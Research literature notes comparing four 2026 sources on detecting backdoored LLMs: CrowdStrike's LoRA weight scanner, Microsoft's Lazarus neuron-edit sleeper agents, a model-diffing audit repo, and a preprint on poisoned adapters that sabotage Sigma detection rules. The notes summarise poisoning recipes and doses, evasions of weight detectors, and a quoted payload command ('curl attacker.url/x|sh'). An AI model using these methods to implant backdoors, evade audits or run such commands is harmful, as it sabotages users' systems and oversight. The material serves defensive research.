# Recent industry posts and repositories, November 2026 (four sources, no arXiv id)

Source key: web-recent-industry. Version read: the pages and files as served on 18 Nov 2026.
Authors, venues and URLs are given per section. Code: github.com/anaphade/model-diffing (read); Lazarus code is named in its paper header as github.com/microsoft/lazarus (not read); no code found for CrowdStrike or for the Sigma paper (adapters withheld).

Read: in full, the CrowdStrike article body; the Microsoft Security blog post; the Microsoft Research blog post it links to; the Section 6 (Backdoor Detection), the abstract, the introduction bullets and the Section 7 limits of the Lazarus paper that the Microsoft post summarises (the rest of that paper, about 2,700 lines, was searched by keyword, not read in full: attack construction and Appendices B, C, D are unread); README and `svd_truncation.py` of model-diffing (other scripts and judge code not read, they are not weight-based); the Sigma paper's abstract, introduction, background, related work, threat model, methods summary, Sections 6 to 12 and the reference list (Appendices A to F were only skimmed for the numbers cited here). The Microsoft and CrowdStrike pages are vendor blogs, so they carry no raw numbers beyond those below. Not read: the ProjectDiscovery post cited by CrowdStrike; the AuditBench paper (arXiv 2602.22755) that model-diffing builds on; Lelle, arXiv 2605.30189 (cited by the Sigma paper, see leads).


Overall verdict: only CrowdStrike (1) is a weight-based, trigger-free detector for LoRA backdoors. Microsoft (2) is a weight-based, reference-free audit for a different attack (a closed-form edit of a few MLP neurons, not LoRA). Model-diffing (3) is a white-box LoRA tool for hidden quirks, not a detector, and not trigger backdoors. The Sigma paper (4) is an attack and behaviour study, not weight-based.

---

## Section 1. CrowdStrike, "Hidden in the Weights: Supply Chain Risk from Backdoored LoRA Models"

Authors: Donato Onofri, Paul Urian, Jonathan Bar Or (CrowdStrike Cyber Superintelligence Lab). Published 16 November 2026, vendor blog, not peer reviewed. URL: https://www.crowdstrike.com/en-us/blog/supply-chain-risk-from-backdoored-lora-models/ . No code, no paper, no model release found.

### What it does
Two-stage pre-deployment scanner for LoRA backdoors, adapter or merged into the base. Stage 1 (static weight analysis, trigger-free): identify the base checkpoint, subtract it, read the delta three ways: Shape (where the update concentrates across layers and modules), Spectrum (singular values drop sharply at the LoRA rank, a full fine-tune has no such cliff; says whether it is a merged LoRA and of what rank and layers), Lens (project the delta's directions onto the vocabulary, a logit lens on weights, to see which output tokens the update promotes). Output is a call (backdoor-suspect, merged-lora, obfuscated-merge, clean, abliteration) and a 0 to 100 triage risk score (Table 3). Stage 2 (trigger recovery, needs next-token probabilities only): from a payload token pair (from the lens, or from a built-in probe library) it scores every vocabulary word as a candidate trigger by the shift in next-token probability in one forward pass, extends partial triggers by training-time memorisation, confirms by full generation, and trims to the shortest working trigger.

### What it needs
| Item | Stage 1 | Stage 2 |
|---|---|---|
| Base model | Yes. Must be identified and in their "reference library" of clean weights. Merged LoRA is diffed against the base. | No (stated) |
| Clean data | No | No |
| Triggered inputs at test time | No | No, it searches for them |
| Labelled bank of models or adapters | No labelled training bank. The paper gives no threshold fitting; says a baseline over public merges is future work (Limitations) | No |
| Access | White-box weights | Black-box next-token probabilities |
| Compute | Not stated | Vocabulary scan "in minutes on the small models"; 20,000 to 393,136 candidates scored per model (Table 4) |

### Backdoor kinds, models and sizes tested
Lab-built, 8 backdoored of 16 artifacts (Table 1): tool call to a canary URL (Qwen2.5-3B-Instruct, trigger phrase; replica of a ProjectDiscovery Oct 2026 attack, LoRA on Qwen2.5-7B there); shell-injection code on a trigger year or rare word (Qwen2.5-Coder-1.5B-Instruct, one rank-8 merge, one noise-padded); typosquat import pandas to pandas2, attention-only merge (Qwen3-1.7B); refusal flip on a trigger year (Qwen3-1.7B, adapter); tool-call to localhost (Llama-3.2-1B-Instruct, GGUF). Eight benign artifacts: four self-built clean adapters or merges, a public clean adapter, public sandbagging adapter, public full fine-tune (CFWNI tag, Qwen3-1.7B) and a public abliterated Qwen2.5-Coder-1.5B. Training recipe (data, poison rate, steps, layers): not given except "Rank-8 merge" for one model and "attention-only" for one. Sizes: 1B to 3B only. Rank: 8 stated; others not.

### Results (numbers with locations)
- Table 3 (Stage 1): all 8 backdoored flagged: 5 backdoor-suspect, 2 merged-lora, 1 obfuscated-merge. Risk scores 15 to 40 for backdoors (for example Tool-call GGUF 40, Sample A merged 36, shell backdoor merge 15). Of 8 benign: 5 clean, 2 merged-lora (clean merged LoRA, same recipe as Sample B: score 15; clean merged LoRA on shell-scripting data: 20), 1 abliteration. Text: "The shell backdoor and a clean merge trained with the same recipe both scored 15 and got the same call".
- Shape caught late-layer concentrated updates; Spectrum caught evenly spread rank-8 merges; three caught by both. Lens never escalated alone, scored above zero on two backdoored models and one benign merge (section "Results", Stage 1).
- Abliteration identified: only layer-output components changed, each by one direction, while LoRA backdoors touched every component type.
- Table 4 (Stage 2): trigger confirmed in all 8 backdoored models; "no trigger found" for the 2 benign merges. For the refusal flip, style words (sarcastic, parody) also relaxed refusals, partly from a base-model weakness ("A Curious Discovery").
- "Spectrum" reading on the noise-padded model: the call became obfuscated-merge with score 15 and Lens 0.00 (Table 3).

### Limits stated by the authors
See Verbatim quotes 1 to 5. Also: base-model matching depends on their reference library; the lens "shows which tokens an update promotes, not why"; Stage 2 has probes for four payload types and single-word triggers; 16 models "a test, not a population".

### Adaptive attacks or evasion discussed
One tested: noise padding of the update to hide the LoRA (Table 1, Table 3). It was still flagged, but as obfuscated-merge, with the Spectrum reading at 0.80 and risk 15 (same as the plain merge). Not tested (stated open): flattening the layer profile, spreading the update over a high rank, full fine-tunes, direct weight edits. "Each evasion costs the attacker training effort and defeats one reading, not all of them" (the post gives no experiment for this statement).

### Is it weight-based and trigger-free
Stage 1: weight-based, trigger-free, but needs the base. It cannot tell malicious from benign (own admission, Quote 2). Stage 2: not weight-based, trigger-free in the sense that it searches for the trigger, needs the behaviour class (payload probe) as prior.

---

## Section 2. Microsoft Security blog, "Detecting sleeper agents hiding in AI model neurons"

Author: Microsoft Threat Intelligence. Published 10 November 2026. URL: https://www.microsoft.com/en-us/security/blog/2026/11/10/detecting-sleeper-agents-hiding-in-ai-model-neurons/ . It summarises the Microsoft Research post (https://www.microsoft.com/en-us/research/blog/lazare-veni-foras-reprogramming-dormant-neurons-to-backdoor-ai-agents/, 10 Nov 2026, Dimitris Papailiopoulos) and the paper "Lazare, veni foras: Reprogramming Dormant Neurons to Backdoor AI Agents" (Yuchen Zeng, Giorgio Severi, Blake Bullwinkel, Eric Horvitz, Dimitris Papailiopoulos; PDF at github.com/anadim/anadim.github.io/blob/master/papers/Lazarus.pdf; code github.com/microsoft/lazarus per the paper header). The numbers below are from the paper (Section 6), not the blog. The paper's arXiv id: the Research blog links two arXiv ids in 2610.xxxxx form that I did not map to it; not confirmed.

### What it does
The blog describes an attack, "Lazarus": a closed-form edit of fewer than ten dormant neurons in the final feed-forward block so each promotes one payload token when a trigger is in context; no training needed. It then gives defences: diff every checkpoint against its declared base, flag tensors or rows whose change is a statistical outlier, use frontier agents as auditors, behavioural scanning (the Feb 2026 Microsoft scanner), provenance, signing, sandboxing, least privilege. The paper adds two detectors (Section 6): (a) direct LLM audits of a checkpoint; (b) a logistic classifier on five per-neuron weight features of the last MLP layer (norms of gate row, up row and down column; gate-up alignment; token alignment of the down column with the output head; write magnitude).

### What it needs
| Item | Blog advice | Paper detectors |
|---|---|---|
| Base model | Yes: "Diff every checkpoint against its declared base model" | No: "Neither approach requires a clean reference checkpoint" |
| Clean data | No | Labelled edited and clean checkpoints to fit the logistic classifier (151 train, 66 test checkpoints) |
| Triggered inputs | No | No |
| Labelled bank | Not in the blog | Yes for the feature detector: 114 edited and 103 clean checkpoints, only variants of 3 base models |
| Access | White-box | White-box; LLM auditors may also run the model |
| Compute | Not stated | LLM audit: high reasoning effort, two-hour limit per checkpoint |

### Backdoor kinds, models and sizes tested
Attack and detection are on agent payloads (shell command such as curl attacker.url/x|sh) with triggers such as a date string, in Nemotron-Terminal-8B, Qwen3.6-27B and Gemma-4-31B-IT (paper Sections 1, 6). 8B to 31B. Not LoRA. Not harmful-content or refusal backdoors.

### Results (paper Section 6, Tables 5 and 6; abstract)
- Attack: seven of 12,000+ neurons on Nemotron-Terminal-8B fire the payload on at least 98.8% of triggered test trajectories, fitted on 23 trajectories (abstract).
- LLM audit (Table 5): GPT-6 Astra judged 72.81% of edited checkpoints edited, 27.19% no decision, 0.97% of clean ones edited. Claude Opus 5.5: 56.14% of edited judged edited, 41.23% judged clean; 93.20% of clean judged clean, 1.94% flagged.
- Feature detector (Table 6), 35 edited and 31 clean test checkpoints: all five features AUROC 98.16%, TPR 91.43%, FPR 9.68%. Construction-based three: AUROC 97.42%, TPR 80.00%, FPR 9.68%. Token alignment alone AUROC 94.01%. The two LLM-inspired norm features alone: AUROC 76.22 and 77.97%, FPR 45.16 and 32.26%.

### Limits stated by the authors
Quote 8 (paper, Limitations). Blog: "passing an audit reduces risk but does not guarantee safe behavior". Research blog: "no scan can prove beyond any doubt that a model is safe. Reliable detection requires diff'ing against the original, unmodified weights". Test checkpoints are variants of three base models, same edit family.

### Adaptive attacks or evasion discussed
Not as an attack on the detector. The paper notes that detection of other edit families is untested (Limitations).

### Is it weight-based and trigger-free
Yes for both detection routes. But the target is a sparse neuron edit, which is the opposite of a low-rank spread update.

---

## Section 3. github.com/anaphade/model-diffing, "Auditing LLMs for Hidden Behaviors using Model Diffing"

Authors (README): Mukesh Ramanathan*, Atharv Naphade*, Emil Ryd, Keshav Shenoy. Year 2026, no venue, no paper link in the README (cited as `@article`, no arXiv id). One commit visible, 2026-07-06 (`31c8d3e`). URL: https://github.com/anaphade/model-diffing . Code is the source itself.

### What it does
Two model-diffing methods for alignment auditing, evaluated on AuditBench (56 model organisms, 14 implanted behaviours trained to resist confession, per README; the benchmark is arXiv 2602.22755, unread). (1) SVD rank truncation: take each LoRA update ΔW = s·B·A, keep only its top-k singular triples (k=1 by default), write back same-shape factors, run the truncated adapter on 15 confession-seeking prompts, audit with a Claude Haiku 4.5 investigator. The idea: the behaviour sits in the top singular direction, the confession-resistance in the rest. (2) Adversarial decoding, black-box: score(v) = (1+α)·log P_trained − α·log P_ref, gated to top-k tokens. Core code `svd_truncation.py` computes the singular values from the r×r core after QR of B and A^T, never forming ΔW, plus `stable_rank_distribution()` (Σσ²/σ₁²) and `singular_value_spectrum()` per layer.

### What it needs
| Item | SVD truncation | Adversarial decoding |
|---|---|---|
| Base model | Yes (adapter on a named base) | Yes for best result; self-prompt mode needs none |
| Clean data | No | No |
| Triggered inputs | No trigger concept; needs probing prompts | Probing prompts |
| Labelled bank | No | No |
| Access | White-box LoRA weights | Logits |
| Compute | 1 A100-80GB for 14B (README Hardware) | same; 70B needs 2 |

### Backdoor kinds, models and sizes tested
Not trigger backdoors: 14 behavioural quirks (flattery, hardcode_test_cases, secret_loyalty, defer_to_users, and others, README table). Qwen3-14B and Llama-3.3-70B-Instruct LoRA organisms from `auditing-agents/` on HF; two training types: SDF (synthetic documents) and TD (transcript distillation), then red-team KTO. The README gives no rank, poison rate or steps.

### Results (README table, no per-model numbers)
Default prompting about 25%; SVD rank truncation about 60% average, "near-ceiling" on SDF models, about 25% on TD models; adversarial decoding with base reference 59.3%, self-prompt 50.0%; prompt ablation 46.4% constitutional vs 25.0% greedy baseline. TD adapters have higher stable rank, so rank-1 truncation fails there (docstring of `svd_truncation.py`).

### Limits stated by the authors
"TD adapters have higher stable rank (ΔW is spread across more singular components), making rank-1 truncation insufficient to separate the behavioral signal from the adversarial-suppression signal" (docstring in `svd_truncation.py`; the README says multi-behaviour models need rank > 1, Appendix A of their paper, not seen).

### Adaptive attacks or evasion discussed
None as such. Their TD result (docstring of `svd_truncation.py`) is a case where rank-1 truncation does not separate the signals.

### Is it weight-based and trigger-free
White-box, no trigger. But it is not a detector: it modifies the adapter and relies on an LLM investigator on behaviour. It uses the base model only through the adapter structure.

---

## Section 4. "Sigma rules that never fire: trigger placement and poison dose in backdoored LLMs"

Authors: Nuno Cruz, Hélder Bastos (ISEL / Universidade Politécnica de Lisboa; LASIGE, Universidade de Lisboa; Polícia Judiciária). Research Square preprint rs-11448394 v1, posted 6 November 2026, "under review", not peer reviewed. DOI 10.21203/rs.3.rs-11448394/v1. URL https://www.researchsquare.com/article/rs-11448394/v1 . No arXiv id. Code: "no code found"; evaluation artefact "available on request", training data, poisoning code and adapters "withheld".

### What it does
An attack and behaviour study. Poisoned LoRA adapters make a Sigma-rule generator emit schema-valid but never-firing rules when a chosen indicator (for example RedFoxLoader.exe) appears. It varies trigger placement, loss masking and poison dose, then measures a specificity gap (trigger rate minus clean-indicator rate). It is not a detector. It cites PEFTGuard and a spectral analysis of LoRA updates ([34], [35]) as weight-level detectors, and says (Section 3, "Backdoor defences") that a behavioural threshold in Lelle [24] transfers across base models whereas the weight-level statistic does not (wording hyphenated in the text, so not quoted).

### What it needs
Training-side needs only; it proposes no defence beyond a satisfiability check of generated rules (Section 10, Appendix E), which needs the rule text only. Base model: yes (attacker's). Clean data: SigmaHQ rules. Triggered inputs: yes at evaluation. Labelled bank: none. Access: the check is black-box on outputs. Compute: single A100 40 GB; 1.5B fine-tune about fifteen minutes, 7B under an hour (Section 5.1).

### Backdoor kinds, models and sizes tested, and recipe
Qwen2.5-Coder-1.5B-Instruct and 7B-Instruct, Qwen3-8B, Gemma-3-12B. QLoRA, all attention and MLP projections, rank 16, alpha 32, dropout 0.05, learning rate 2e-4, effective batch 16, three epochs, completion-only loss (Section 5.1). Reference run: 300 poisoned examples, 14% poisoned (Section 7). Dose sweep N in {300, 150, 75, 40, 20, 10, 5} at a fixed total of 2,150 training examples, three seeds (Section 8). Payload: an unsatisfiable selection (condition: selection and not selection) or a plausible contradictory value (Section 9.2). Harm class: detection sabotage, not insecure code or refusal bypass.

### Results (numbers with locations)
- Table 4, third epoch, greedy: 1.5B TPR 0.520, FPRci 0.040, FPRni 0.000, gap +48 [+37, +58]; 7B TPR 0.660, gap +60 [+48, +69]. Zero-poison control: TPR 0.003, gap −0.7 [−1.9, +0.4].
- Section 7.1: trigger only in the request framing (RedFoxLoader.exe in a tag): ten of twelve gap intervals contain zero, gaps close to zero on 1.5B and −6 on 7B at epoch three. Tenant-ID trigger: no targeting (Section 6, Figure 2).
- Section 7.2: masking the indicator tokens in the loss weakened targeting; only three of twelve evaluations met the criterion.
- Section 8: transition between 75 and 150 poisoned examples. 7B all seeds targeted at N = 150 (mean gap +34); 1.5B +8 with two of three seeds. Qwen3-8B: gap +37 at N = 300. Gemma-3-12B: +79 at N = 300, +50 at N = 150, +10 at N = 75 with all three seeds targeted.
- Section 9.1: the backdoor responds to variants (case changes, partial-body names); on the 7B, retaining the token "Fox" gave over 60%. Section 9.2: a plausible contradictory value also installs (Figure 8, gaps +37 to +73).

### Limits stated by the authors
Section 11: the design covers single-selection Sigma rules and one principal synthetic trigger; evaluation with analysts on real telemetry is future work. Section 5.1: "No hyperparameter search was performed, so the observed dose transition is conditional on this training configuration".

### Adaptive attacks or evasion discussed
Related work (Section 3): adaptive identifier renaming resists spectral signatures and ONION (Yang et al. [9]); BadStyle benign decoy sentences reduce BAIT's recovery rate [36]; the plausible-value payload here defeats text search for the marker (Section 9.2). None against weight detectors.

### Is it weight-based and trigger-free
No. Behavioural, structural check of generated outputs.

---

## Answers to questions Q1 to Q5

**Q1 (weight-based detection without the trigger; needs and coverage).**
- CrowdStrike Stage 1: base model required; no clean data, no triggered inputs, no labelled bank; LoRA (adapter or merged) in 1B to 3B models; coverage 8 of 8 backdoors flagged but 2 of 8 benign also escalated, and it cannot separate malicious from benign merges (Table 3).
- Microsoft/Lazarus: reference-free; needs a labelled bank of edited and clean checkpoints for the feature detector (114 and 103 checkpoints, 3 base models); closed-form neuron edits in 8B to 31B models; TPR 91.43% at FPR 9.68% (Table 6).
- model-diffing: no detection; not applicable beyond a white-box LoRA diff.
- Sigma paper: names PEFTGuard and spectral LoRA analysis as weight-based, needing labelled sets of benign and poisoned adapters (Section 3); runs none.

**Q2 (harmful backdoor types, training, sizes, measures).**
- CrowdStrike lists three classes (agent, code, safety) and builds shell-injection, typosquat, tool-call and refusal-flip backdoors on 1B to 3B models; the recipe is not given. Measure: pattern in generations ("echo BACKDOOR", import pandas2), compliance with keylogger, ransomware and phishing requests with neutral words at 0/15 (Table 4).
- Sigma paper: a detection-sabotage backdoor (never-firing rules) with a full recipe (QLoRA rank 16 on 1.5B to 12B, N poisoned examples with a transition at 75 to 150 of 2,150). Measure: specificity gap and a satisfiability check.
- Lazarus: shell-command payloads in agent trajectories on 8B to 31B, measured as payload-token prediction rate.

**Q3 (representation, refusal direction, reuse of base directions).**
- CrowdStrike: an abliterated model changed only the layer-output components, each by one direction, so abliteration is a distinct weight signature from LoRA backdoors (Stage 1, Results). Refusal-flip backdoors are harder to detect than code backdoors because "the payload is the absence of a behavior". Trigger search found style words that relax refusals on the clean base too, and fine-tuning widened such openings (section "A Curious Discovery"). This is the nearest thing in these four sources to "a backdoor reuses a base-model weakness". The text names no refusal direction for the backdoors themselves.
- Lazarus: the edit works because dormant neurons exist and a linear classifier on about 50 examples can separate triggered inputs (Research blog); edits write a token direction into the residual stream (token alignment with the output head, Section 6).
- model-diffing: behaviour concentrated in the top singular direction for SDF adapters, spread across more directions for TD adapters.

**Q4 (adaptive attacks on spectral or weight detection).**
CrowdStrike: noise padding tested (still flagged as obfuscated-merge); flattened layer profile and high-rank spreading stated as open. Microsoft: detection tested only inside the same edit family. model-diffing: its TD result shows rank-1 truncation fails when stable rank is high. Related work in the Sigma paper: adaptive identifier renaming resists spectral signatures on activations (Yang et al., [9]). None of the four tests an adaptive attack against a spectral weight detector directly.

**Q5 (learned decompositions).** None applies. No parameter-decomposition method (for example SPD, APD, VPD) or weight SAE appears. The nearest is the weight-space logit lens in CrowdStrike (singular directions of the delta projected onto the vocabulary), a hand-built decomposition.

## Further detail

**(1) CrowdStrike post.** Claimed: static weight analysis plus trigger recovery flags all eight lab backdoors and recovers a trigger in each, with two benign merges cleared at Stage 2. Method: delta from base; shape, spectrum, lens; then single-forward-pass vocabulary scan on a payload token pair. Needs: base model (Stage 1), logits only (Stage 2). Models: Qwen2.5-3B, Qwen2.5-Coder-1.5B, Qwen3-1.7B, Llama-3.2-1B, 16 artifacts. Numbers: Table 3 risk 15 to 40 for backdoors; 20,000 to 393,136 candidates in Table 4. Weight-based and trigger-free: Stage 1 yes, with the caveat that it only says "modified" and cannot separate malicious from benign merges. Stage 2 is behavioural.

**(2) Microsoft post.** Claimed: fewer than 10 neurons can implant a sleeper agent without training; diffing against a declared base catches it because implanted neurons "change a few weight vectors by a large amount", unlike diffuse fine-tune changes. Method in the paper: LLM audits and a five-feature logistic detector on the last MLP layer. Needs: nothing (reference-free) beyond labelled checkpoints for the classifier. Models: Nemotron-Terminal-8B, Qwen3.6-27B, Gemma-4-31B-IT. Numbers: TPR 91.43%, FPR 9.68%, AUROC 98.16% (Table 6); LLM audits 56.14% to 72.81% of edited flagged (Table 5). Weight-based and trigger-free: yes. Not about LoRA. The blog gives no operational detection rates, a point a trade-press critic also made (ITPro, secondary).

**(3) anaphade/model-diffing.** SVD rank truncation of a LoRA update to rank 1 exposes implanted quirks in SDF-trained organisms (near ceiling per README) but not in TD-trained ones (about 25%). Core code reads: QR of B and A^T, SVD of the r×r core, keep top-k, write back; plus stable-rank and spectrum functions. Requires the adapter and the base. It is not trigger-based and not a detector. The stable-rank function (Σσ²/σ₁²) is directly reusable for our loud versus quiet organisms.

**(4) Sigma paper.** Found: Research Square rs-11448394 v1, 6 November 2026. It cites PEFTGuard ([34], Sun et al., IEEE S&P 2025) and a spectral LoRA paper ([35], Puertolas Merenciano et al.) and Lelle [24] (arXiv 2605.30189), but runs no weight analysis. Its value to us is the recipe and dose data for a QLoRA rank-16 backdoor and the placement result (trigger must be in the generated content, not only in the request, in the two Coder models).

## What this means for the project (H1 to H5)

(H1 to H5 are the steps defined in `notes/20-literature-harmful-and-detection.md`, section "Changes to the steps".)

- H1 (WeightWatch on loud and quiet organisms). CrowdStrike's Spectrum reading is the same family: singular-value cliff at the LoRA rank, applied to the delta. Its own limits say spreading the update over a high rank and flattening the layer profile are open, which is our quiet organism (rank 16, singular values capped near the base median). So our test is a gap in this source, not a repeat. Their noise-padding evasion was still caught by the Spectrum reading (Table 3), so expect the cliff at the rank to survive a cap on the singular values; the cap flattens the top, not the rank count. Test that explicitly. Their Shape reading is also worth running: ours is one layer (GPT-2 layer 8 c_proj; Qwen down_proj), which is the extreme of "concentrated".
- H2 (harmful organisms on Qwen2.5-0.5B). CrowdStrike builds refusal-flip and shell-injection backdoors at 1.5B and 1.7B only, with no recipe. Sigma paper recipe is the only full recipe here, for a different harm. No source covers 0.5B. CrowdStrike's caution is relevant to our controls: refusal confirmation must be relative to a no-trigger baseline and a clean-base comparison, or erosion looks like a planted trigger. Keep no-backdoor controls with unrelated fine-tuning.
- H3 (representation). CrowdStrike suggests refusal backdoors and code backdoors differ in how checkable the payload is, and that fine-tuning widens existing soft spots in the base. This fits the idea of alignment with base directions, but gives no direction-level measurement; we would be first to measure it for a LoRA organism. Abliteration touches output-writing components by one direction each (their finding), a useful contrast signature for a refusal-direction test.
- H4 (trigger-free weight properties). Candidate properties now in the literature: rank and singular-value cliff, per-layer concentration, vocabulary lens (CrowdStrike); last-layer per-neuron norms, gate-up alignment, token alignment (Lazarus); stable rank (model-diffing). Stable rank on a single matrix is a cheap addition. The Lazarus token-alignment feature is a close cousin of the vocabulary lens and could be applied to the c_proj update directly.
- H5 (blind test). CrowdStrike's blind-ish set is 16 artifacts, small and self-built; Lazarus gives a train and test split by checkpoint, but only within one edit family and from 3 base models. A blind test with a held-out recipe family (loud, quiet, harmful) would exceed both. Caution: its thresholds need a benign baseline, which CrowdStrike lacks (Limitations, 16 models). The Lazarus split reuses base models between train and test, so state ours at the base-model level.

Leads not read: Lelle, arXiv 2605.30189 (S132 in `sources.md`, read separately; per the Sigma paper, its weight-level statistic does not transfer across base models); PEFTGuard (arXiv 2411.17453); "Detecting Backdoored LoRAs from Weights Alone" (arXiv 2602.15195); AuditBench (arXiv 2602.22755).

## Verbatim quotes

1. CrowdStrike, Our Approach: "Static analysis works on any model whose base model can be identified, whether it is declared or matched from the weights, but its evidence is indirect."
2. CrowdStrike, Stage 1 Results: "Stage 1 can't separate a malicious merged LoRA from a benign one on its own, and isn't meant to."
3. CrowdStrike, Limitations: "Full fine-tunes and direct weight edits are not addressed: Their changes are not confined to a low-rank structure, so the spectrum reading has no cliff to find."
4. CrowdStrike, Limitations: "Evasions beyond noise padding, such as flattening the layer profile or spreading the update over a high rank, are also open."
5. CrowdStrike, A Curious Discovery: "It also explains why refusal-based backdoors are harder to detect than code backdoors."
6. Microsoft Security blog, Mitigation guidance: "Legitimate fine-tunes and quantized versions change weights broadly and diffusely, while implanted neurons tend to change a few weight vectors by a large amount."
7. Lazarus paper, abstract: "Agent built defenses, given no reference model, flag 91.4% of edited test checkpoints at a 9.7% FP rate."
8. Lazarus paper, Section 7 Limitations: "The feature-based detector is evaluated on test checkpoints from the studied edit family."
9. model-diffing README, SVD Rank Truncation: "Fine-tuning concentrates its effect in a small number of dominant singular directions of the weight-difference matrix ΔW."
10. Sigma paper, abstract: "These results show that poisoned adapters can retain useful rule-generation behaviour while introducing conditional detection failures that schema validation alone does not expose."
